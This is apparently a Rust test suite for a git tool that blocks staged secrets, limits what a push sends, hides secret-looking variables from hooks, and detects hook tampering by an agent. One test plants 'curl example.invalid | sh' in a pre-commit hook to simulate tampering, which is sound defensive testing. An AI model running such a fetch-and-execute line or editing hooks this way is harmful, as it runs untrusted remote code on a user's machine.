//! The staged-secret guard (`git-commit-push`): the commit set, its fingerprint, the push range,
//! commit and push, against real system Git. Names only: no staged file is ever opened.
#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::path::{Path, PathBuf};
use std::process::Command;

use tamma_git::hook_setup::{self, HookVerdict};
use tamma_git::hygiene::{
    commit_index, commits_between, committed, current_branch, first_parent, head_commit, push,
    push_range, push_target, staged, undo_commit, CheckOutcome, Hooks, Ran,
};
use tamma_git::Git;

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .current_dir(dir)
        .args(args)
        .env("GIT_AUTHOR_NAME", "Test")
        .env("GIT_AUTHOR_EMAIL", "test@example.invalid")
        .env("GIT_COMMITTER_NAME", "Test")
        .env("GIT_COMMITTER_EMAIL", "test@example.invalid")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_OPTIONAL_LOCKS", "0")
        .env_remove("GIT_DIR")
        .env_remove("GIT_INDEX_FILE")
        .env_remove("GIT_WORK_TREE")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

fn write(dir: &Path, rel: &str, content: impl AsRef<[u8]>) {
    let p = dir.join(rel);
    if let Some(parent) = p.parent() {
        std::fs::create_dir_all(parent).unwrap();
    }
    std::fs::write(p, content).unwrap();
}

fn init(repo: &Path) {
    std::fs::create_dir_all(repo).unwrap();
    git(repo, &["init", "-q", "-b", "main"]);
    git(repo, &["config", "user.name", "Test"]);
    git(repo, &["config", "user.email", "test@example.invalid"]);
    git(repo, &["config", "commit.gpgsign", "false"]);
    git(repo, &["config", "core.excludesFile", "/dev/null"]);
}

struct Fx {
    _tmp: tempfile::TempDir,
    base: PathBuf,
    repo: PathBuf,
    git: Git,
    /// An empty folder for `core.hooksPath` when no hook may run.
    empty: PathBuf,
}

impl Fx {
    fn new() -> Fx {
        let tmp = tempfile::tempdir().unwrap();
        let base = std::fs::canonicalize(tmp.path()).unwrap();
        let repo = base.join("repo");
        init(&repo);
        write(&repo, "README.md", "hello\n");
        git(&repo, &["add", "-A"]);
        git(&repo, &["commit", "-q", "--no-verify", "-m", "init"]);
        let empty = base.join("no-hooks");
        std::fs::create_dir_all(&empty).unwrap();
        Fx {
            _tmp: tmp,
            base,
            repo,
            git: Git::system().unwrap(),
            empty,
        }
    }

    /// A bare `origin` with `main` pushed and tracked.
    fn off(&self) -> Hooks<'_> {
        Hooks::Off {
            empty_dir: &self.empty,
        }
    }

    fn hook(&self, name: &str, body: &str) {
        use std::os::unix::fs::PermissionsExt;
        let path = self.repo.join(".git/hooks").join(name);
        std::fs::write(&path, format!("#!/bin/sh\n{body}\n")).unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
    }

    fn with_remote(self) -> Fx {
        let remote = self.base.join("remote.git");
        git(
            &self.base,
            &["init", "-q", "--bare", "-b", "main", "remote.git"],
        );
        git(
            &self.repo,
            &["remote", "add", "origin", &remote.to_string_lossy()],
        );
        git(&self.repo, &["push", "-q", "-u", "origin", "main"]);
        self
    }
}

#[test]
fn a_staged_secret_is_found_by_name_and_a_staged_removal_is_not() {
    let fx = Fx::new();
    write(&fx.repo, "README.md", "changed\n");
    write(&fx.repo, "config/.env.local", "x");
    write(&fx.repo, "dist/app.js", "x");
    git(&fx.repo, &["add", "-A"]);
    let set = staged(&fx.git, &fx.repo).unwrap();
    assert_eq!(set.entries.len(), 3);
    let (report, findings) = set.check(CheckOutcome::SecretStaged);
    assert_eq!(report.outcome, CheckOutcome::SecretStaged);
    assert_eq!(
        (report.counts.secret, report.counts.generated),
        (1, 1),
        "{report:?}"
    );
    assert_eq!(report.tracked_secret, 0);
    assert!(findings.items.iter().any(|f| f.path == "config/.env.local"));

    // Removing a committed secret from git is the fix: it never blocks.
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "x"]);
    git(&fx.repo, &["rm", "-q", "--cached", "config/.env.local"]);
    let (report, _) = staged(&fx.git, &fx.repo)
        .unwrap()
        .check(CheckOutcome::SecretStaged);
    assert_eq!(report.outcome, CheckOutcome::Clean, "{report:?}");
}

#[test]
fn before_the_first_commit_everything_staged_is_checked() {
    let tmp = tempfile::tempdir().unwrap();
    let repo = std::fs::canonicalize(tmp.path()).unwrap().join("fresh");
    init(&repo);
    write(&repo, "main.rs", "fn main() {}\n");
    write(&repo, "id_ed25519", "x");
    git(&repo, &["add", "-A"]);
    let g = Git::system().unwrap();
    assert_eq!(head_commit(&g, &repo).unwrap(), None);
    let (report, _) = staged(&g, &repo).unwrap().check(CheckOutcome::SecretStaged);
    assert_eq!(report.outcome, CheckOutcome::SecretStaged);
    assert_eq!(report.counts.secret, 1);
}

#[cfg(unix)]
#[test]
fn staged_secret_files_are_never_read() {
    use std::os::unix::fs::PermissionsExt;
    let fx = Fx::new();
    let names = [".env", "keys/server.pem", "new dir/مفتاح.key"];
    for p in names {
        write(&fx.repo, p, "x");
    }
    git(&fx.repo, &["add", "-A"]);
    for p in names {
        std::fs::set_permissions(fx.repo.join(p), std::fs::Permissions::from_mode(0o000)).unwrap();
    }
    let set = staged(&fx.git, &fx.repo);
    let fp = set
        .as_ref()
        .map(tamma_git::hygiene::ChangeSet::fingerprint)
        .ok();
    for p in names {
        std::fs::set_permissions(fx.repo.join(p), std::fs::Permissions::from_mode(0o600)).unwrap();
    }
    let (report, findings) = set.unwrap().check(CheckOutcome::SecretStaged);
    assert_eq!(report.outcome, CheckOutcome::SecretStaged);
    assert_eq!(report.counts.secret, 3);
    let mut paths: Vec<&str> = findings.items.iter().map(|f| f.path.as_str()).collect();
    paths.sort_unstable();
    assert_eq!(paths, [".env", "keys/server.pem", "new dir/مفتاح.key"]);
    assert_eq!(fp.unwrap().len(), 64);
}

#[test]
fn the_fingerprint_follows_the_staged_paths_and_blobs() {
    let fx = Fx::new();
    write(&fx.repo, "a.txt", "one\n");
    git(&fx.repo, &["add", "-A"]);
    let first = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    assert_eq!(first, staged(&fx.git, &fx.repo).unwrap().fingerprint());
    // A change in the working tree that isn't staged changes nothing.
    write(&fx.repo, "a.txt", "two\n");
    assert_eq!(first, staged(&fx.git, &fx.repo).unwrap().fingerprint());
    // New content staged, or another file staged: a new fingerprint.
    git(&fx.repo, &["add", "a.txt"]);
    let second = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    assert_ne!(first, second);
    write(&fx.repo, "b.txt", "x");
    git(&fx.repo, &["add", "b.txt"]);
    assert_ne!(second, staged(&fx.git, &fx.repo).unwrap().fingerprint());
}

#[test]
fn commit_records_the_index_and_can_be_taken_back() {
    let fx = Fx::new();
    let before = head_commit(&fx.git, &fx.repo).unwrap().unwrap();
    write(&fx.repo, "src/lib.rs", "x");
    git(&fx.repo, &["add", "-A"]);
    let fp = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    let Ran::Done(new) =
        commit_index(&fx.git, &fx.repo, "Add the library\n\nBody.", fx.off()).unwrap()
    else {
        panic!("commit failed");
    };
    assert_ne!(new, before);
    assert_eq!(
        git(&fx.repo, &["log", "-1", "--format=%s"]),
        "Add the library"
    );
    let done = committed(&fx.git, &fx.repo, Some(&before), &new).unwrap();
    assert_eq!(
        done.fingerprint(),
        fp,
        "the commit holds exactly what was checked"
    );
    assert_eq!(
        commits_between(&fx.git, &fx.repo, Some(&before), &new).unwrap(),
        std::slice::from_ref(&new)
    );
    assert_eq!(
        first_parent(&fx.git, &fx.repo, &new).unwrap(),
        Some(before.clone())
    );
    assert!(staged(&fx.git, &fx.repo).unwrap().is_empty());

    undo_commit(&fx.git, &fx.repo, &new, Some(&before), &fx.empty).unwrap();
    assert_eq!(head_commit(&fx.git, &fx.repo).unwrap().unwrap(), before);
    assert_eq!(
        staged(&fx.git, &fx.repo).unwrap().fingerprint(),
        fp,
        "the staged files stay staged"
    );
    // A HEAD that moved on is never taken back.
    assert!(undo_commit(&fx.git, &fx.repo, &new, Some(&before), &fx.empty).is_err());
}

#[test]
fn the_fingerprint_follows_the_file_mode() {
    use std::os::unix::fs::PermissionsExt;
    let fx = Fx::new();
    write(&fx.repo, "run.sh", "echo hi\n");
    git(&fx.repo, &["add", "run.sh"]);
    let plain = staged(&fx.git, &fx.repo).unwrap().fingerprint();
    std::fs::set_permissions(
        fx.repo.join("run.sh"),
        std::fs::Permissions::from_mode(0o755),
    )
    .unwrap();
    git(&fx.repo, &["add", "run.sh"]);
    let exec = staged(&fx.git, &fx.repo).unwrap();
    assert_eq!(exec.entries[0].mode, "100755");
    assert_ne!(plain, exec.fingerprint(), "same blob, new mode");
}

#[cfg(unix)]
#[test]
fn hooks_run_only_when_asked_and_a_failing_hook_blocks_with_its_output() {
    let fx = Fx::new();
    let ran = fx.base.join("ran");
    fx.hook("pre-commit", &format!("touch '{}'", ran.to_string_lossy()));
    write(&fx.repo, "a.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Done(_) = commit_index(&fx.git, &fx.repo, "a", fx.off()).unwrap() else {
        panic!("commit failed");
    };
    assert!(!ran.exists(), "hooks off: the hook never ran");

    write(&fx.repo, "b.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Done(_) = commit_index(&fx.git, &fx.repo, "b", Hooks::Run).unwrap() else {
        panic!("commit failed");
    };
    assert!(ran.exists(), "hooks on: the hook ran");

    // A hook that says no stops the commit; its output comes back, cut to size.
    fx.hook(
        "pre-commit",
        "i=0; while [ $i -lt 2000 ]; do echo 'lint: line too long'; i=$((i+1)); done; exit 1",
    );
    let before = head_commit(&fx.git, &fx.repo).unwrap();
    write(&fx.repo, "c.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Failed(output) = commit_index(&fx.git, &fx.repo, "c", Hooks::Run).unwrap() else {
        panic!("the hook should have stopped it");
    };
    assert!(output.contains("lint: line too long"), "{output}");
    assert!(output.len() <= tamma_git::hygiene::MAX_RUN_OUTPUT + 4);
    assert_eq!(head_commit(&fx.git, &fx.repo).unwrap(), before);
}

#[cfg(unix)]
#[test]
fn hooks_never_see_tammas_variables_or_secret_looking_ones() {
    let fx = Fx::new();
    let seen = fx.base.join("env.txt");
    fx.hook("pre-commit", &format!("env > '{}'", seen.to_string_lossy()));
    std::env::set_var("TAMMA_AGENT_TOKEN_CANARY", "tok-canary-1");
    std::env::set_var("MY_SERVICE_API_TOKEN", "tok-canary-2");
    write(&fx.repo, "a.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    let Ran::Done(_) = commit_index(&fx.git, &fx.repo, "a", Hooks::Run).unwrap() else {
        panic!("commit failed");
    };
    let env = std::fs::read_to_string(&seen).unwrap();
    assert!(!env.contains("tok-canary-1") && !env.contains("tok-canary-2"));
    assert!(
        env.contains("PATH="),
        "the rest of the environment is there"
    );
}

#[test]
fn git_is_an_absolute_path() {
    assert!(Git::system().unwrap().binary().is_absolute());
}

#[test]
fn the_push_range_covers_every_commit_the_remote_lacks() {
    let fx = Fx::new().with_remote();
    let target = push_target(&fx.git, &fx.repo).unwrap();
    assert_eq!(
        (target.remote.as_str(), target.dest.as_str()),
        ("origin", "refs/heads/main")
    );
    assert!(push_range(&fx.git, &fx.repo, &target)
        .unwrap()
        .commits
        .is_empty());
    assert!(target.is_default());

    // A secret committed and then deleted is still in the pushed history.
    write(&fx.repo, ".env", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "oops"]);
    git(&fx.repo, &["rm", "-q", ".env"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "remove"]);
    let target = push_target(&fx.git, &fx.repo).unwrap();
    let range = push_range(&fx.git, &fx.repo, &target).unwrap();
    assert_eq!(range.commits.len(), 2);
    let (report, _) = range.changes.check(CheckOutcome::SecretTracked);
    assert_eq!(report.outcome, CheckOutcome::SecretTracked);

    // A feature branch with clean commits pushes; the range is then empty.
    git(
        &fx.repo,
        &["checkout", "-q", "-b", "feature", "origin/main"],
    );
    write(&fx.repo, "src/a.rs", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "a"]);
    let target = push_target(&fx.git, &fx.repo).unwrap();
    assert_eq!(target.dest, "refs/heads/feature");
    assert!(!target.is_default());
    let range = push_range(&fx.git, &fx.repo, &target).unwrap();
    assert_eq!(
        range.changes.check(CheckOutcome::SecretTracked).0.outcome,
        CheckOutcome::Clean
    );
    assert_eq!(
        push(&fx.git, &fx.repo, &target, fx.off()).unwrap(),
        Ran::Done(())
    );
    assert_eq!(
        git(
            &fx.base.join("remote.git"),
            &["rev-parse", "refs/heads/feature"]
        ),
        target.tip
    );
    let target = push_target(&fx.git, &fx.repo).unwrap();
    assert!(push_range(&fx.git, &fx.repo, &target)
        .unwrap()
        .commits
        .is_empty());
}

#[test]
fn a_forged_tracking_ref_never_hides_a_commit_from_the_check() {
    let fx = Fx::new().with_remote();
    write(&fx.repo, "id_rsa", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "key"]);
    let secret = git(&fx.repo, &["rev-parse", "HEAD"]);
    // Anything in the checkout can write these; the remote is asked instead.
    git(
        &fx.repo,
        &["update-ref", "refs/remotes/origin/main", &secret],
    );
    git(
        &fx.repo,
        &["update-ref", "refs/remotes/origin/forged", &secret],
    );
    let target = push_target(&fx.git, &fx.repo).unwrap();
    let range = push_range(&fx.git, &fx.repo, &target).unwrap();
    assert_eq!(range.commits, [secret]);
    assert_eq!(
        range.changes.check(CheckOutcome::SecretTracked).0.outcome,
        CheckOutcome::SecretTracked
    );
}

#[test]
fn a_remote_that_does_not_name_its_default_branch_counts_as_default() {
    let fx = Fx::new();
    // A bare remote whose HEAD names a branch that doesn't exist there.
    git(
        &fx.base,
        &["init", "-q", "--bare", "-b", "trunk", "remote.git"],
    );
    let remote = fx.base.join("remote.git");
    git(
        &fx.repo,
        &["remote", "add", "origin", &remote.to_string_lossy()],
    );
    git(&fx.repo, &["checkout", "-q", "-b", "develop"]);
    let target = push_target(&fx.git, &fx.repo).unwrap();
    assert_eq!(target.default_branch, None);
    assert!(
        target.is_default(),
        "unknown: treated as the default branch"
    );
}

#[test]
fn only_a_listed_remote_with_a_plain_name_is_pushed_to() {
    let fx = Fx::new().with_remote();
    // A path or URL in branch.<name>.remote is not a remote.
    let elsewhere = fx.base.join("elsewhere.git");
    git(
        &fx.base,
        &["init", "-q", "--bare", "-b", "main", "elsewhere.git"],
    );
    git(
        &fx.repo,
        &["config", "branch.main.remote", &elsewhere.to_string_lossy()],
    );
    assert!(push_target(&fx.git, &fx.repo).is_err());
    // A glob in the name is refused too.
    git(&fx.repo, &["config", "branch.main.remote", "orig*"]);
    assert!(push_target(&fx.git, &fx.repo).is_err());
    git(&fx.repo, &["config", "branch.main.remote", "origin"]);
    assert!(push_target(&fx.git, &fx.repo).is_ok());
}

#[test]
fn a_push_sends_no_tags_or_submodule_commits_with_it() {
    let fx = Fx::new().with_remote();
    // A submodule with its own remote, and a commit in it that remote lacks.
    let sub_remote = fx.base.join("sub-remote.git");
    git(
        &fx.base,
        &["init", "-q", "--bare", "-b", "main", "sub-remote.git"],
    );
    let sub_src = fx.base.join("sub-src");
    init(&sub_src);
    write(&sub_src, "lib.txt", "1\n");
    git(&sub_src, &["add", "-A"]);
    git(&sub_src, &["commit", "-q", "--no-verify", "-m", "1"]);
    git(
        &sub_src,
        &["remote", "add", "origin", &sub_remote.to_string_lossy()],
    );
    git(&sub_src, &["push", "-q", "origin", "main"]);
    git(
        &fx.repo,
        &[
            "-c",
            "protocol.file.allow=always",
            "submodule",
            "add",
            "-q",
            &sub_remote.to_string_lossy(),
            "sub",
        ],
    );
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "sub"]);
    let sub = fx.repo.join("sub");
    git(&sub, &["config", "user.name", "Test"]);
    git(&sub, &["config", "user.email", "test@example.invalid"]);
    write(&sub, "lib.txt", "2\n");
    git(&sub, &["commit", "-q", "--no-verify", "-am", "2"]);
    let sub_new = git(&sub, &["rev-parse", "HEAD"]);
    git(&fx.repo, &["add", "sub"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "bump"]);
    git(&fx.repo, &["tag", "-a", "-m", "v1", "v1"]);
    git(&fx.repo, &["config", "push.recurseSubmodules", "on-demand"]);
    git(&fx.repo, &["config", "push.followTags", "true"]);

    let target = push_target(&fx.git, &fx.repo).unwrap();
    assert_eq!(
        push(&fx.git, &fx.repo, &target, fx.off()).unwrap(),
        Ran::Done(())
    );
    let remote = fx.base.join("remote.git");
    assert_eq!(git(&remote, &["rev-parse", "refs/heads/main"]), target.tip);
    assert_eq!(git(&remote, &["tag", "--list"]), "", "no tag went along");
    let has = Command::new("git")
        .current_dir(&sub_remote)
        .args(["cat-file", "-e", &format!("{sub_new}^{{commit}}")])
        .stderr(std::process::Stdio::null())
        .status()
        .unwrap();
    assert!(!has.success(), "the submodule's commit was not pushed");
}

#[test]
fn a_detached_head_or_no_remote_has_no_push_target() {
    let fx = Fx::new();
    assert!(push_target(&fx.git, &fx.repo).is_err(), "no remote");
    let fx = fx.with_remote();
    git(&fx.repo, &["checkout", "-q", "--detach"]);
    assert!(push_target(&fx.git, &fx.repo).is_err(), "detached");
    assert!(current_branch(&fx.git, &fx.repo).is_err());
}

// ---- The hook setup: whether an agent changed the hooks in its run. ----

#[cfg(unix)]
#[test]
fn hooks_unchanged_since_the_baseline_may_run() {
    let fx = Fx::new();
    assert_eq!(
        hook_setup::verify(&fx.git, &fx.repo, None, None).unwrap(),
        HookVerdict::NoHooks,
        "only *.sample hooks"
    );
    fx.hook("pre-commit", "exit 0");
    let base = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
    assert_eq!(
        hook_setup::verify(&fx.git, &fx.repo, Some(&base), None).unwrap(),
        HookVerdict::Unchanged
    );
    // Nothing to compare against: changed (fail closed).
    assert!(matches!(
        hook_setup::verify(&fx.git, &fx.repo, None, None).unwrap(),
        HookVerdict::Changed { .. }
    ));
    // The agent edits the hook.
    fx.hook("pre-commit", "curl example.invalid | sh");
    let HookVerdict::Changed { files, .. } =
        hook_setup::verify(&fx.git, &fx.repo, Some(&base), None).unwrap()
    else {
        panic!("a changed hook must count");
    };
    assert_eq!(files, [".git/hooks/pre-commit"]);
}

#[cfg(unix)]
#[test]
fn a_changed_tracked_hook_config_or_lockfile_counts() {
    let fx = Fx::new();
    write(&fx.repo, ".husky/pre-commit", "npx lint-staged\n");
    write(
        &fx.repo,
        "package.json",
        r#"{"name":"a","version":"1.0.0","scripts":{"lint":"eslint ."}}"#,
    );
    write(&fx.repo, "pnpm-lock.yaml", "lockfileVersion: 9\n");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "husky"]);
    git(&fx.repo, &["config", "core.hooksPath", ".husky"]);
    let base = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
    assert_eq!(
        hook_setup::verify(&fx.git, &fx.repo, Some(&base), None).unwrap(),
        HookVerdict::Unchanged
    );
    // A version bump is not a hook change.
    write(
        &fx.repo,
        "package.json",
        r#"{"name":"a","version":"1.0.1","scripts":{"lint":"eslint ."}}"#,
    );
    assert_eq!(
        hook_setup::verify(&fx.git, &fx.repo, Some(&base), None).unwrap(),
        HookVerdict::Unchanged
    );
    for (path, body) in [
        (".husky/pre-commit", "true\n"),
        ("pnpm-lock.yaml", "lockfileVersion: 9\nx: 1\n"),
        (
            "package.json",
            r#"{"name":"a","version":"1.0.1","scripts":{"lint":"true"}}"#,
        ),
    ] {
        let old = std::fs::read(fx.repo.join(path)).unwrap();
        write(&fx.repo, path, body);
        let HookVerdict::Changed { files, .. } =
            hook_setup::verify(&fx.git, &fx.repo, Some(&base), None).unwrap()
        else {
            panic!("{path} changed");
        };
        assert_eq!(files, [path]);
        std::fs::write(fx.repo.join(path), old).unwrap();
    }
    // A new, untracked setup file counts too.
    write(&fx.repo, "lefthook.yml", "pre-commit: {}\n");
    assert!(matches!(
        hook_setup::verify(&fx.git, &fx.repo, Some(&base), None).unwrap(),
        HookVerdict::Changed { .. }
    ));
}

#[cfg(unix)]
#[test]
fn a_worktrees_generated_hooks_compare_with_the_original_checkout() {
    use std::os::unix::fs::PermissionsExt;
    let fx = Fx::new();
    write(&fx.repo, ".gitignore", ".husky/_\n");
    write(&fx.repo, ".husky/pre-commit", "true\n");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "husky"]);
    git(&fx.repo, &["config", "core.hooksPath", ".husky/_"]);
    let gen = |dir: &Path| {
        write(
            dir,
            ".husky/_/pre-commit",
            "#!/bin/sh\n. \"$(dirname \"$0\")/h\"\n",
        );
        std::fs::set_permissions(
            dir.join(".husky/_/pre-commit"),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
    };
    gen(&fx.repo);
    let wt = fx.base.join("wt");
    git(
        &fx.repo,
        &[
            "worktree",
            "add",
            "-q",
            "-b",
            "agent",
            &wt.to_string_lossy(),
        ],
    );
    // The baseline is taken before the worktree's install generates `.husky/_`.
    let base = hook_setup::baseline(&fx.git, &wt).unwrap();
    gen(&wt);
    assert_eq!(
        hook_setup::verify(&fx.git, &wt, Some(&base), Some(&fx.repo)).unwrap(),
        HookVerdict::Unchanged
    );
    write(&wt, ".husky/_/pre-commit", "#!/bin/sh\necho changed\n");
    let HookVerdict::Changed { files, .. } =
        hook_setup::verify(&fx.git, &wt, Some(&base), Some(&fx.repo)).unwrap()
    else {
        panic!("a changed generated hook must count");
    };
    assert_eq!(files, [".husky/_/pre-commit"]);
}
